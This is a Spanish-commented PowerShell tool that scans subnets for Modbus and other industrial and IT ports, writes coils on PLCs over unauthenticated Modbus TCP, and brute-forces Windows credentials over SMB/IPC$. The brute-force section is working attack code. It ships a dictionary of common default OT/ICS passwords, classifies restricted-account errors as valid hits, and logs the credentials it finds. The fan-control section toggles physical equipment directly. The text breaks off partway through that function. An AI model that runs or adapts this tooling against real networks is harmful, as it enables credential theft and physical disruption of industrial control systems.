# ============================================================
#  sc2_final.ps1 - Modbus PLC Controller + Network Scanner
#  v3 - Escaneo paralelo (runspaces), resultados persistentes,
#       toggle rapido de coil con sesion recordada
# ============================================================

# ---- Estado de sesion del PLC (se recuerda entre usos) ----
$script:SessionPLC = @{
    IP          = ""
    Port        = 502
    UnitID      = 1
    CoilAddress = 0
}

# ---- Lista de dispositivos/coils guardados para control multiple ----
# Cada entrada: @{ Label=""; IP=""; Port=502; UnitID=1; CoilAddress=0 }
$script:CoilList = [System.Collections.Generic.List[hashtable]]::new()

# ============================================================
#  BANNER (sin Clear-Host para preservar historial en pantalla)
# ============================================================
function Write-Banner {
    Write-Host ""
    Write-Host "  +-+-+-+-+-+-+-+-+-+  I N D R A M I N D  +-+-+-+-+-+-+-+-+-+" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "   _____           _                     _           _" -ForegroundColor Cyan
    Write-Host "  |_   _|         | |                   (_)         | |  " -ForegroundColor Cyan
    Write-Host "    | |  _ __   __| |_ __ __ _ _ __ ___  _ _ __   __| |" -ForegroundColor Cyan
    Write-Host "    | | | '_ \ / _' | '__/ _' | '_ ' _ \| | '_ \ / _  |" -ForegroundColor Cyan
    Write-Host "   _| |_| | | | (_| | | | (_| | | | | | | | | | | (_| |" -ForegroundColor Cyan
    Write-Host "  |_____|_| |_|\__,_|_|  \__,_|_| |_| |_|_|_| |_|\__,_|" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "       PLC Modbus Controller + Industrial Network Scanner" -ForegroundColor DarkCyan
    Write-Host "  +----------------------------------------------------------+" -ForegroundColor DarkGray
    Write-Host ""
}

function Pause-Menu {
    Write-Host ""
    Write-Host "Presiona ENTER para volver al menu..." -ForegroundColor DarkGray
    $null = Read-Host
}

# ============================================================
#  UTILIDAD - Test de puerto TCP con timeout
# ============================================================
function Test-TcpPort {
    param([string]$IP, [int]$Port, [int]$TimeoutMs = 500)
    try {
        $tcp = New-Object System.Net.Sockets.TcpClient
        $ar  = $tcp.BeginConnect($IP, $Port, $null, $null)
        $ok  = $ar.AsyncWaitHandle.WaitOne($TimeoutMs, $false)
        if ($ok -and $tcp.Connected) { $tcp.Close(); return $true }
        $tcp.Close(); return $false
    } catch { return $false }
}

# ============================================================
#  MODBUS - Construccion de paquete FC05
# ============================================================
function Build-ModbusFC05Packet {
    param([int]$unitID, [int]$coilAddress, [UInt16]$coilValue)
    $transactionID = [UInt16](Get-Random -Minimum 1 -Maximum 65535)
    $bytes = New-Object System.Collections.Generic.List[byte]
    $bytes.AddRange([byte[]]([BitConverter]::GetBytes($transactionID)[1..0]))
    $bytes.AddRange([byte[]]([BitConverter]::GetBytes([UInt16]0)[1..0]))
    $bytes.AddRange([byte[]]([BitConverter]::GetBytes([UInt16]6)[1..0]))
    $bytes.Add([byte]$unitID)
    $bytes.Add([byte]5)
    $bytes.AddRange([byte[]]([BitConverter]::GetBytes([UInt16]$coilAddress)[1..0]))
    $bytes.AddRange([byte[]]([BitConverter]::GetBytes($coilValue)[1..0]))
    return $bytes.ToArray()
}

# ============================================================
#  MODBUS - Envio y validacion FC05
# ============================================================
function Invoke-ModbusWriteCoil {
    param(
        [string]$plcIP,
        [int]$port        = 502,
        [int]$unitID      = 1,
        [int]$coilAddress,
        [string]$Action   = "On",
        [switch]$Quiet
    )

    if ($coilAddress -lt 0 -or $coilAddress -gt 65535) {
        Write-Host "  [ERROR] coilAddress debe estar entre 0 y 65535" -ForegroundColor Red
        return
    }

    $coilValue = if ($Action -eq "On") { [UInt16]0xFF00 } else { [UInt16]0x0000 }
    $packet    = Build-ModbusFC05Packet -unitID $unitID -coilAddress $coilAddress -coilValue $coilValue

    $client = New-Object System.Net.Sockets.TcpClient
    $client.ReceiveTimeout = 2000
    $client.SendTimeout    = 2000

    try {
        $client.Connect($plcIP, $port)
        $stream    = $client.GetStream()
        $stream.Write($packet, 0, $packet.Length)

        $buffer    = New-Object byte[] 12
        $bytesRead = $stream.Read($buffer, 0, $buffer.Length)

        if (-not $Quiet) {
            Write-Host ("  Bytes leidos  : {0}" -f $bytesRead)
            Write-Host ("  FC respuesta  : {0}" -f $buffer[7])
        }

        $respAddr = [BitConverter]::ToUInt16([byte[]]($buffer[8..9][1..0]), 0)
        $respVal  = [BitConverter]::ToUInt16([byte[]]($buffer[10..11][1..0]), 0)

        if (-not $Quiet) {
            Write-Host ("  Echo Addr     : {0}" -f $respAddr)
            Write-Host ("  Echo Val      : 0x{0:X4}" -f $respVal)
        }

        if ($buffer[7] -ge 0x80) { throw "Excepcion Modbus FC=0x$("{0:X2}" -f $buffer[7])" }
        if ($buffer[7] -ne 5)    { throw "Function Code inesperado: $($buffer[7])" }
        if ($respAddr -ne $coilAddress) { throw "Direccion eco no coincide" }
        if ($respVal  -ne $coilValue)   { throw "Valor eco no coincide" }

        $symbol = if ($Action -eq "On") { "ON  [=====]" } else { "OFF [     ]" }
        Write-Host "  [OK] Coil $coilAddress -> $symbol" -ForegroundColor Green
    }
    catch {
        Write-Host "  [ERROR] $($_.Exception.Message)" -ForegroundColor Red
    }
    finally {
        if ($stream) { $stream.Close() }
        $client.Close()
    }
}

# ============================================================
#  CONTROL RAPIDO - Toggle con sesion recordada
# ============================================================
function Invoke-QuickControl {
    Write-Banner
    Write-Host "  --- Control Rapido de Coil ---" -ForegroundColor Cyan

    if ($script:SessionPLC.IP -ne "") {
        Write-Host ""
        Write-Host "  Sesion actual:" -ForegroundColor DarkCyan
        Write-Host "    IP          : $($script:SessionPLC.IP)" -ForegroundColor DarkGray
        Write-Host "    Coil Addr   : $($script:SessionPLC.CoilAddress)" -ForegroundColor DarkGray
        Write-Host ""
        $reusar = Read-Host "  Usar mismos datos? [S/n]"
        $accionRapida = ($reusar -eq "" -or $reusar -match '^[Ss]')
    } else {
        $accionRapida = $false
    }

    if (-not $accionRapida) {
        $ip = Read-Host "  IP del PLC"
        $script:SessionPLC.IP = $ip

        $script:SessionPLC.Port   = 502
        $script:SessionPLC.UnitID = 1

        $cIn = Read-Host "  Coil Address"
        $script:SessionPLC.CoilAddress = [int]$cIn
    }

    Write-Host ""
    Write-Host "  Comandos: 1=ON   2=OFF   t=Toggle   q=Salir" -ForegroundColor Yellow
    Write-Host ""

    $lastState = "Off"

    while ($true) {
        $key = Read-Host "  Accion"
        switch ($key.ToLower()) {
            "1" {
                Invoke-ModbusWriteCoil -plcIP $script:SessionPLC.IP -port $script:SessionPLC.Port `
                    -unitID $script:SessionPLC.UnitID -coilAddress $script:SessionPLC.CoilAddress `
                    -Action "On" -Quiet
                $lastState = "On"
            }
            "2" {
                Invoke-ModbusWriteCoil -plcIP $script:SessionPLC.IP -port $script:SessionPLC.Port `
                    -unitID $script:SessionPLC.UnitID -coilAddress $script:SessionPLC.CoilAddress `
                    -Action "Off" -Quiet
                $lastState = "Off"
            }
            "t" {
                $newState = if ($lastState -eq "On") { "Off" } else { "On" }
                Invoke-ModbusWriteCoil -plcIP $script:SessionPLC.IP -port $script:SessionPLC.Port `
                    -unitID $script:SessionPLC.UnitID -coilAddress $script:SessionPLC.CoilAddress `
                    -Action $newState -Quiet
                $lastState = $newState
            }
            "q" { return }
            default { Write-Host "  Usa 1, 2, t o q" -ForegroundColor DarkGray }
        }
    }
}

# ============================================================
#  SCANNER - Obtiene subnet automaticamente
# ============================================================
function Get-LocalSubnet {
    $adapters = Get-NetIPAddress -AddressFamily IPv4 |
        Where-Object { $_.PrefixOrigin -ne "WellKnown" -and $_.IPAddress -notlike "127.*" }
    if (-not $adapters) { return $null }
    $adapter = $adapters | Select-Object -First 1
    $parts   = $adapter.IPAddress -split '\.'
    $subnet  = "$($parts[0]).$($parts[1]).$($parts[2])"
    return $subnet
}

# ============================================================
#  SCANNER - Seleccion de segmento de red a escanear
# ============================================================
function Select-Subnet {
    # Detectar todos los adaptadores activos
    $adapters = Get-NetIPAddress -AddressFamily IPv4 |
        Where-Object { $_.PrefixOrigin -ne "WellKnown" -and $_.IPAddress -notlike "127.*" } |
        Sort-Object IPAddress

    Write-Host ""
    Write-Host "  Segmento a escanear:" -ForegroundColor White
    Write-Host ""

    $i = 1
    $subnets = @()
    foreach ($a in $adapters) {
        $parts  = $a.IPAddress -split '\.'
        $base   = "$($parts[0]).$($parts[1]).$($parts[2])"
        $subnets += $base
        Write-Host ("  [{0}] {1}.1-254   (tu IP: {2}/{3})" -f $i, $base, $a.IPAddress, $a.PrefixLength) -ForegroundColor Cyan
        $i++
    }

    Write-Host "  [M] Ingresar segmento manualmente" -ForegroundColor White
    Write-Host "  [V] Escanear varios segmentos (lista)" -ForegroundColor White
    Write-Host ""
    $sel = Read-Host "  Opcion"

    if ($sel -match '^\d+$') {
        $idx = [int]$sel - 1
        if ($idx -ge 0 -and $idx -lt $subnets.Count) {
            $chosen = @($subnets[$idx])
            Write-Host "  [i] Segmento seleccionado: $($chosen[0]).1-254" -ForegroundColor DarkCyan
            return $chosen
        } else {
            Write-Host "  [!] Opcion invalida, usando el primer adaptador." -ForegroundColor Yellow
            return @($subnets[0])
        }
    }
    elseif ($sel -match '^[Mm]') {
        $manual = Read-Host "  Ingresa la base de red (ej: 172.16.10)"
        Write-Host "  [i] Segmento manual: $manual.1-254" -ForegroundColor DarkCyan
        return @($manual.Trim())
    }
    elseif ($sel -match '^[Vv]') {
        Write-Host "  Ingresa los segmentos separados por coma (ej: 10.10.1,10.10.2,192.168.5)" -ForegroundColor DarkGray
        $raw = Read-Host "  Segmentos"
        $list = $raw -split ',' | ForEach-Object { $_.Trim() } | Where-Object { $_ -ne "" }
        Write-Host "  [i] Segmentos a escanear: $($list -join '  |  ')" -ForegroundColor DarkCyan
        return $list
    }
    else {
        Write-Host "  [!] Opcion invalida, usando el primer adaptador." -ForegroundColor Yellow
        return @($subnets[0])
    }
}

# ============================================================
#  SCANNER - FC 43 Device Identification
# ============================================================
function Get-ModbusDeviceId {
    param([string]$IP, [int]$Port = 502)
    try {
        $pdu = [byte[]]@(0x00,0x01,0x00,0x00,0x00,0x05,0x01,0x2B,0x0E,0x01,0x00)
        $client = New-Object System.Net.Sockets.TcpClient
        $client.ReceiveTimeout = 1000
        $client.SendTimeout    = 1000
        $client.Connect($IP, $Port)
        $stream = $client.GetStream()
        $stream.Write($pdu, 0, $pdu.Length)
        $buf   = New-Object byte[] 256
        $count = $stream.Read($buf, 0, $buf.Length)
        $stream.Close(); $client.Close()

        if ($count -gt 8 -and $buf[7] -eq 0x2B) {
            if ($count -gt 16) {
                $objLen = $buf[15]
                if ($objLen -gt 0 -and ($objLen + 16) -le $count) {
                    $vendor = [System.Text.Encoding]::ASCII.GetString($buf[16..($objLen + 15)])
                    return "Vendor: $vendor"
                }
            }
            return "FC43 OK (sin datos de objeto)"
        }
        elseif ($count -gt 0) { return "Resp $count bytes FC=0x$("{0:X2}" -f $buf[7])" }
        return "Puerto abierto"
    } catch { return "Puerto abierto (sin Device ID)" }
}

# ============================================================
#  SCANNER PARALELO con Runspaces (PS 5.1+)
#  Lanza MaxThreads conexiones simultaneas
# ============================================================
function Invoke-ParallelPortScan {
    param(
        [string]$Subnet,
        [int[]]$Ports,
        [int]$TimeoutMs  = 300,
        [int]$MaxThreads = 50
    )

    $results = [System.Collections.Concurrent.ConcurrentBag[PSObject]]::new()
    $pool    = [RunspaceFactory]::CreateRunspacePool(1, $MaxThreads)
    $pool.Open()
    $jobs    = @()

    $scanBlock = {
        param($ip, $ports, $timeoutMs)
        $open = @()
        foreach ($p in $ports) {
            try {
                $tcp = New-Object System.Net.Sockets.TcpClient
                $ar  = $tcp.BeginConnect($ip, $p, $null, $null)
                $ok  = $ar.AsyncWaitHandle.WaitOne($timeoutMs, $false)
                if ($ok -and $tcp.Connected) { $open += $p }
                $tcp.Close()
            } catch {}
        }
        return [PSCustomObject]@{ IP = $ip; OpenPorts = $open }
    }

    1..254 | ForEach-Object {
        $ip = "$Subnet.$_"
        $ps = [PowerShell]::Create()
        $ps.RunspacePool = $pool
        $null = $ps.AddScript($scanBlock).AddArgument($ip).AddArgument($Ports).AddArgument($TimeoutMs)
        $jobs += [PSCustomObject]@{ PS = $ps; Handle = $ps.BeginInvoke() }
    }

    Write-Host "  Hilos lanzados: $($jobs.Count)  (max paralelos: $MaxThreads)" -ForegroundColor DarkGray
    Write-Host "  Recopilando resultados..." -ForegroundColor DarkGray

    foreach ($job in $jobs) {
        $res = $job.PS.EndInvoke($job.Handle)
        $job.PS.Dispose()
        if ($res -and $res.OpenPorts.Count -gt 0) { $results.Add($res) }
    }

    $pool.Close(); $pool.Dispose()
    return $results
}

# ============================================================
#  ESCANEO MODBUS - paralelo
# ============================================================
function Invoke-ModbusScan {
    $subnets = Select-Subnet
    $allResults = @()

    foreach ($subnet in $subnets) {
        Write-Host ""
        Write-Host "  Escaneando Modbus en $subnet.1-254 ..." -ForegroundColor Yellow
        $sw = [System.Diagnostics.Stopwatch]::StartNew()

        $raw = Invoke-ParallelPortScan -Subnet $subnet -Ports @(502) -TimeoutMs 300 -MaxThreads 60

        $sw.Stop()
        Write-Host ("  Segmento $subnet completado en {0:N1}s" -f $sw.Elapsed.TotalSeconds) -ForegroundColor DarkCyan

        foreach ($hostEntry in ($raw | Sort-Object { [Version]$_.IP })) {
            Write-Host "  [+] $($hostEntry.IP) :502 ABIERTO - Leyendo Device ID..." -ForegroundColor Green
            $info = Get-ModbusDeviceId -IP $hostEntry.IP -Port 502
            Write-Host "      Info: $info" -ForegroundColor Cyan
            $allResults += [PSCustomObject]@{ IP = $hostEntry.IP; Puerto = 502; Servicio = "Modbus TCP"; Info = $info }
        }
    }

    Write-Host ""
    if ($allResults.Count -eq 0) {
        Write-Host "  No se encontraron dispositivos Modbus." -ForegroundColor Yellow
    } else {
        Write-Host "  =================== RESUMEN MODBUS ===================" -ForegroundColor Cyan
        $allResults | Format-Table -AutoSize
    }
}

# ============================================================
#  ESCANEO PUERTOS COMUNES - paralelo
# ============================================================
function Invoke-CommonPortScan {
    $subnets = Select-Subnet

    $portMap = [ordered]@{
        21    = "FTP"
        22    = "SSH"
        23    = "Telnet"
        25    = "SMTP"
        80    = "HTTP"
        102   = "S7 Siemens"
        135   = "RPC"
        161   = "SNMP"
        443   = "HTTPS"
        445   = "SMB"
        502   = "Modbus TCP"
        771   = "RSLogix/EIP"
        1433  = "MSSQL"
        1911  = "Fox/Niagara"
        2222  = "EtherNet/IP"
        3389  = "RDP"
        4840  = "OPC-UA"
        5900  = "VNC"
        8080  = "HTTP-Alt"
        9600  = "OMRON FINS"
        18245 = "GE SRTP"
        20000 = "DNP3"
        44818 = "EtherNet/IP CIP"
        47808 = "BACnet"
    }

    $allResults = @()

    foreach ($subnet in $subnets) {
        Write-Host ""
        Write-Host "  Escaneando $subnet.1-254  ($($portMap.Count) puertos) ..." -ForegroundColor Yellow
        $sw = [System.Diagnostics.Stopwatch]::StartNew()

        $raw = Invoke-ParallelPortScan -Subnet $subnet -Ports ([int[]]$portMap.Keys) -TimeoutMs 300 -MaxThreads 50

        $sw.Stop()
        Write-Host ("  Segmento $subnet completado en {0:N1}s" -f $sw.Elapsed.TotalSeconds) -ForegroundColor DarkCyan

        foreach ($hostEntry in ($raw | Sort-Object { [Version]$_.IP })) {
            $labels = $hostEntry.OpenPorts | ForEach-Object { "$_/$($portMap[$_])" }
            Write-Host "  [+] $($hostEntry.IP)" -ForegroundColor Green
            $labels | ForEach-Object { Write-Host "       -> $_" -ForegroundColor Cyan }
            $allResults += [PSCustomObject]@{
                IP              = $hostEntry.IP
                PuertosAbiertos = ($labels -join "  |  ")
            }
        }
    }

    Write-Host ""
    if ($allResults.Count -eq 0) {
        Write-Host "  No se encontraron hosts activos." -ForegroundColor Yellow
    } else {
        Write-Host "  ================ RESUMEN DE HOSTS ================" -ForegroundColor Cyan
        $allResults | Format-Table -AutoSize -Wrap
    }
}

# ============================================================
#  RDP BRUTE FORCE - Genera diccionario de ejemplo
# ============================================================
function New-RdpDictionary {
    param([string]$Path)

    $entries = @(
        "Administrator,admin"
        "Administrator,password"
        "Administrator,123456"
        "Administrator,1234"
        "Administrator,12345678"
        "Administrator,Admin123"
        "Administrator,admin123"
        "Administrator,Welcome1"
        "Administrator,P@ssw0rd"
        "Administrator,Password1"
        "Administrator,letmein"
        "Administrator,changeme"
        "Administrator,qwerty"
        "Administrator,abc123"
        "Administrator,pass"
        "Administrator,root"
        "Administrator,toor"
        "Administrator,test"
        "Administrator,guest"
        "Administrator,admin@123"
        "Administrator,"
        "admin,admin"
        "admin,password"
        "admin,1234"
        "admin,admin123"
        "admin,Admin123"
        "admin,P@ssw0rd"
        "admin,"
        "admin,12345"
        "admin,qwerty"
        "user,user"
        "user,password"
        "user,1234"
        "user,user123"
        "user,"
        "guest,guest"
        "guest,password"
        "guest,"
        "operator,operator"
        "operator,1234"
        "operator,password"
        "operator,Op3r@tor"
        "operator,"
        "scada,scada"
        "scada,1234"
        "scada,password"
        "scada,Scada123"
        "scada,"
        "hmi,hmi"
        "hmi,1234"
        "hmi,password"
        "hmi,"
        "plc,plc"
        "plc,1234"
        "plc,password"
        "plc,"
        "service,service"
        "service,1234"
        "service,password"
        "service,Service1"
        "service,"
        "support,support"
        "support,1234"
        "support,password"
        "support,"
        "root,root"
        "root,toor"
        "root,1234"
        "root,password"
        "root,"
        "supervisor,supervisor"
        "supervisor,1234"
        "supervisor,password"
        "supervisor,"
        "engineer,engineer"
        "engineer,1234"
        "engineer,password"
        "engineer,Eng1n33r"
        "engineer,"
        "technician,technician"
        "technician,1234"
        "technician,password"
        "technician,"
        "maintenance,maintenance"
        "maintenance,1234"
        "maintenance,password"
        "maintenance,"
        "factory,factory"
        "factory,1234"
        "factory,password"
        "factory,"
        "system,system"
        "system,1234"
        "system,password"
        "system,Syst3m!"
        "system,"
        "control,control"
        "control,1234"
        "control,password"
        "control,"
        "remote,remote"
        "remote,1234"
        "remote,password"
        "remote,"
        "Administrator,Passw0rd!"
        "Administrator,Summer2024"
        "Administrator,Winter2024"
        "Administrator,Company123"
        "Administrator,Admin@2024"
    )

    "usuario,password" | Out-File -FilePath $Path -Encoding UTF8
    $entries | Out-File -FilePath $Path -Encoding UTF8 -Append
    Write-Host "  [+] Diccionario creado: $Path ($($entries.Count) entradas)" -ForegroundColor Green
}

# ============================================================
#  RDP BRUTE FORCE - Carga diccionario desde TXT o CSV
# ============================================================
function Import-RdpDictionary {
    param([string]$Path)

    if (-not (Test-Path $Path)) {
        Write-Host "  [ERROR] No se encontro el archivo: $Path" -ForegroundColor Red
        return $null
    }

    $ext     = [System.IO.Path]::GetExtension($Path).ToLower()
    $entries = @()

    if ($ext -eq ".csv") {
        # CSV con encabezado: usuario,password
        $raw = Import-Csv -Path $Path -Header "usuario","password" |
               Where-Object { $_.usuario -ne "usuario" }   # saltar encabezado si existe
        foreach ($row in $raw) {
            $entries += [PSCustomObject]@{ User = $row.usuario.Trim(); Pass = $row.password.Trim() }
        }
    } else {
        # TXT: una entrada por linea en formato usuario,password
        $lines = Get-Content -Path $Path | Where-Object { $_ -match "," -and $_ -notmatch "^usuario" }
        foreach ($line in $lines) {
            $parts = $line.Split(",", 2)
            if ($parts.Count -eq 2) {
                $entries += [PSCustomObject]@{ User = $parts[0].Trim(); Pass = $parts[1].Trim() }
            }
        }
    }

    Write-Host "  [i] Diccionario cargado: $($entries.Count) combinaciones" -ForegroundColor DarkCyan
    return $entries
}

# ============================================================
#  RDP BRUTE FORCE - Intento de autenticacion via CredSSP/NLA
#  Usa cmdkey + mstsc o el metodo nativo .NET para verificar
#  credenciales sin abrir ventana de escritorio remoto
# ============================================================
function Test-RdpCredential {
    param([string]$IP, [int]$Port = 3389, [string]$User, [string]$Pass)

    # Metodo: WNetAddConnection2 contra \\IP\IPC$ con limpieza de cache previa.
    # Para WORKGROUP se usa "IP\usuario" como nombre cualificado.
    try {
        Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class NetAuth2 {
    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)]
    public struct NETRESOURCE {
        public int dwScope;
        public int dwType;
        public int dwDisplayType;
        public int dwUsage;
        public string lpLocalName;
        public string lpRemoteName;
        public string lpComment;
        public string lpProvider;
    }
    [DllImport("mpr.dll", CharSet=CharSet.Unicode)]
    public static extern int WNetAddConnection2(
        ref NETRESOURCE lpNetResource,
        string lpPassword,
        string lpUsername,
        int dwFlags);
    [DllImport("mpr.dll", CharSet=CharSet.Unicode)]
    public static extern int WNetCancelConnection2(
        string lpName, int dwFlags, bool fForce);
}
"@ -ErrorAction SilentlyContinue

        $share         = "\\$IP\IPC$"
        $qualifiedUser = "$IP\$User"

        # Eliminar conexion cacheada previa para evitar falsos negativos
        [NetAuth2]::WNetCancelConnection2($share, 0, $true) | Out-Null
        Start-Sleep -Milliseconds 100

        $nr = New-Object NetAuth2+NETRESOURCE
        $nr.dwType       = 1   # RESOURCETYPE_DISK
        $nr.lpRemoteName = $share

        # Flag 4 = CONNECT_TEMPORARY: no persiste en el sistema
        $ret = [NetAuth2]::WNetAddConnection2([ref]$nr, $Pass, $qualifiedUser, 4)

        # Limpiar si exitoso
        if ($ret -eq 0) {
            [NetAuth2]::WNetCancelConnection2($share, 0, $true) | Out-Null
            return @{ OK = $true; Note = "" }
        }

        # Codigos que indican credencial valida con restriccion:
        # 5=ACCESS_DENIED(UAC) 1327=ACCOUNT_RESTRICTION 1328=INVALID_LOGON_HOURS
        # 1329=INVALID_WORKSTATION 1330=PASSWORD_EXPIRED 1331=ACCOUNT_DISABLED
        $validWithRestriction = @{
            5    = "UAC/restriccion - CREDENCIAL POSIBLEMENTE VALIDA"
            1327 = "restriccion de cuenta"
            1328 = "horario de logon invalido"
            1329 = "workstation invalida"
            1330 = "password expirada"
            1331 = "cuenta deshabilitada"
        }

        if ($validWithRestriction.ContainsKey($ret)) {
            return @{ OK = $true; Note = " [$($validWithRestriction[$ret])]" }
        }

        return @{ OK = $false; Note = "" }
    }
    catch {
        return @{ OK = $false; Note = "" }
    }
}

# ============================================================
#  RDP BRUTE FORCE - Funcion principal
# ============================================================
function Invoke-RdpBruteForce {
    Write-Banner
    Write-Host "  --- Fuerza Bruta RDP (puerto 3389) ---" -ForegroundColor Cyan
    Write-Host "  ADVERTENCIA: Usar solo en equipos propios o con autorizacion." -ForegroundColor Yellow
    Write-Host ""

    # --- Target IP ---
    $targetIP = Read-Host "  IP objetivo (ej: 10.10.1.10)"
    if ($targetIP -eq "") { Write-Host "  IP requerida." -ForegroundColor Red; Pause-Menu; return }

    # Verificar que puerto 3389 este abierto antes de atacar
    Write-Host "  Verificando puerto 3389..." -ForegroundColor DarkGray
    if (-not (Test-TcpPort -IP $targetIP -Port 3389 -TimeoutMs 1000)) {
        Write-Host "  [!] Puerto 3389 cerrado o inaccesible en $targetIP" -ForegroundColor Red
        Pause-Menu; return
    }
    Write-Host "  [+] Puerto 3389 abierto." -ForegroundColor Green
    Write-Host ""

    # --- Diccionario ---
    Write-Host "  Opciones de diccionario:" -ForegroundColor White
    Write-Host "   [1] Generar diccionario de ejemplo (100 entradas OT/ICS)" -ForegroundColor White
    Write-Host "   [2] Cargar diccionario existente (TXT o CSV)" -ForegroundColor White
    Write-Host ""
    $dOpt = Read-Host "  Opcion"

    $dictPath = ""
    switch ($dOpt) {
        "1" {
            $dictPath = Join-Path $PSScriptRoot "rdp_dict.txt"
            New-RdpDictionary -Path $dictPath
        }
        "2" {
            $dictPath = Read-Host "  Ruta del archivo (TXT o CSV)"
            $dictPath = $dictPath.Trim('"')
        }
        default {
            Write-Host "  Opcion no valida." -ForegroundColor Red
            Pause-Menu; return
        }
    }

    $creds = Import-RdpDictionary -Path $dictPath
    if (-not $creds -or $creds.Count -eq 0) {
        Write-Host "  [ERROR] Diccionario vacio o invalido." -ForegroundColor Red
        Pause-Menu; return
    }

    # --- Delay entre intentos (evitar lockout) ---
    Write-Host ""
    $delayIn = Read-Host "  Delay entre intentos en ms [500] (0 = sin delay, cuidado con lockout)"
    $delay   = if ($delayIn -eq "") { 500 } else { [int]$delayIn }

    # --- Log de resultados ---
    $logPath = Join-Path $PSScriptRoot "rdp_results_$(Get-Date -Format 'yyyyMMdd_HHmmss').txt"

    Write-Host ""
    Write-Host "  Iniciando ataque contra $targetIP con $($creds.Count) combinaciones..." -ForegroundColor Yellow
    Write-Host "  Log: $logPath" -ForegroundColor DarkGray
    Write-Host "  (Ctrl+C para detener)" -ForegroundColor DarkGray
    Write-Host ""

    $found    = @()
    $attempt  = 0
    $sw       = [System.Diagnostics.Stopwatch]::StartNew()

    foreach ($cred in $creds) {
        $attempt++
        $user = $cred.User
        $pass = $cred.Pass
        $passDisplay = if ($pass -eq "") { "(vacio)" } else { $pass }

        Write-Host ("  [{0,3}/{1}] {2,-20} / {3}" -f $attempt, $creds.Count, $user, $passDisplay) -NoNewline

        $res = Test-RdpCredential -IP $targetIP -Port 3389 -User $user -Pass $pass

        if ($res.OK) {
            Write-Host ("  --> EXITO!{0}" -f $res.Note) -ForegroundColor Green
            $hit = "EXITO | $targetIP | $user | $passDisplay$($res.Note)"
            $found += $hit
            $hit | Out-File -FilePath $logPath -Encoding UTF8 -Append
        } else {
            Write-Host "  --> fallo" -ForegroundColor DarkGray
            "FALLO | $targetIP | $user | $passDisplay" | Out-File -FilePath $logPath -Encoding UTF8 -Append
        }

        if ($delay -gt 0) { Start-Sleep -Milliseconds $delay }
    }

    $sw.Stop()
    Write-Host ""
    Write-Host ("  Completado en {0:N1} segundos. {1} intentos." -f $sw.Elapsed.TotalSeconds, $attempt) -ForegroundColor DarkCyan
    Write-Host ""

    if ($found.Count -gt 0) {
        Write-Host "  ============= CREDENCIALES VALIDAS ENCONTRADAS =============" -ForegroundColor Green
        $found | ForEach-Object { Write-Host "  $_" -ForegroundColor Green }
        Write-Host "  Log completo: $logPath" -ForegroundColor DarkCyan
    } else {
        Write-Host "  No se encontraron credenciales validas." -ForegroundColor Yellow
        Write-Host "  Log guardado: $logPath" -ForegroundColor DarkGray
    }

    Pause-Menu
}

# ============================================================
#  VENTILADOR - Control dedicado con SET/RESET (Motor_Bit)
#  Coil 1 = Ventilador (encender)
#  Coil 3 = Ventilador_off (apagar)
# ============================================================
$script:VentiladorConfig = @{
    IP             = "192.168.1.3"
    Port           = 502
    UnitID         = 1
    CoilEncender   = 1   # Ventilador     -> Rung 1 SET Motor_Bit
    CoilApagar     = 3   # Ventilador_off -> Rung 2 RESET Motor_Bit
    PulseMs        = 300 # duracion del pulso de apagado
}

function Invoke-VentiladorControl {
    Write-Banner
    Write-Host "  --- Control Ventilador (_IO_EM_DO_00) ---" -ForegroundColor Cyan
    Write-Host ""

    # Mostrar config actual y permitir cambiarla
    Write-Host "  Config actual:" -ForegroundColor DarkCyan
    Write-Host "    IP            : $($script:VentiladorConfig.IP)" -ForegroundColor DarkGray
    Write-Host "    Coil Encender : $($script:VentiladorConfig.CoilEncender)  (Ventilador)" -ForegroundColor DarkGray
    Write-Host "    Coil Apagar   : $($script:VentiladorConfig.CoilApagar)  (Ventilador_off)" -ForegroundColor DarkGray
    Write-Host ""

    $cambiar = Read-Host "  Cambiar IP o configuracion? [s/N]"
    if ($cambiar -match '^[Ss]') {
        $v = Read-Host "  IP del PLC [$($script:VentiladorConfig.IP)]"
        if ($v -ne "") { $script:VentiladorConfig.IP = $v }

        $v = Read-Host "  Coil Encender [$($script:VentiladorConfig.CoilEncender)]"
        if ($v -ne "") { $script:VentiladorConfig.CoilEncender = [int]$v }

        $v = Read-Host "  Coil Apagar [$($script:VentiladorConfig.CoilApagar)]"
        if ($v -ne "") { $script:VentiladorConfig.CoilApagar = [int]$v }
    }

    Write-Host ""
    Write-Host "  Comandos: 1=ENCENDER   2=APAGAR   q=Salir" -ForegroundColor Yellow
    Write-Host ""

    $estadoVisual = "DESCONOCIDO"

    while ($true) {
        Write-Host ("  Estado actual: [ {0} ]" -f $estadoVisual) -ForegroundColor $(if ($estadoVisual -eq "ON") { "Green" } elseif ($estadoVisual -eq "OFF") { "Red" } else { "DarkGray" })
        $key = (Read-Host "  Accion").ToLower()

        switch ($key) {
            "1" {
                Write-Host "  Encendiendo ventilador..." -ForegroundColor Yellow
                # Pulso en Ventilador (SET Motor_Bit via Rung 1)
                Invoke-ModbusWriteCoil -plcIP $script:VentiladorConfig.IP `
                    -port $script:VentiladorConfig.Port `
                    -unitID $script:VentiladorConfig.UnitID `
                    -coilAddress $script:VentiladorConfig.CoilEncender `
                    -Action "On" -Quiet
                Start-Sleep -Milliseconds $script:VentiladorConfig.PulseMs
                Invoke-ModbusWriteCoil -plcIP $script:VentiladorConfig.IP `
                    -port $script:VentiladorConfig.Port `
                    -unitID $script:VentiladorConfig.UnitID `
                    -coilAddress $script:VentiladorConfig.CoilEncender `
                    -Action "Off" -Quiet
                Write-Host "  [OK] Ventilador ENCENDIDO" -ForegroundColor Green
                $estadoVisual = "ON"
            }
            "2" {
                Write-Host "  Apagando ventilador..." -ForegroundColor Yellow
                # Pulso en Ventilador_off (RESET Motor_Bit via Rung 2)
                Invoke-ModbusWriteCoil -plcIP $script:VentiladorConfig.IP `
                    -port $script:VentiladorConfig.Port `
                    -unitID $script:VentiladorConfig.UnitID `
                    -coilAddress $script:VentiladorConfig.CoilApagar `
                    -Action "On" -Quiet
                Start-Sleep -Milliseconds $script:VentiladorConfig.PulseMs
                Invoke-ModbusWriteCoil -plcIP $script:VentiladorConfig.IP `
                    -port $script:VentiladorConfig.Port `
                    -unitID $script:VentiladorConfig.UnitID `
                    -coilAddress $script:VentiladorConfig.CoilApagar `
                    -Action "Off" -Quiet
                Write-Host "  [OK] Ventilador APAGADO" -ForegroundColor Red
                $estadoVisual = "OFF"
            }
            "q" { return }
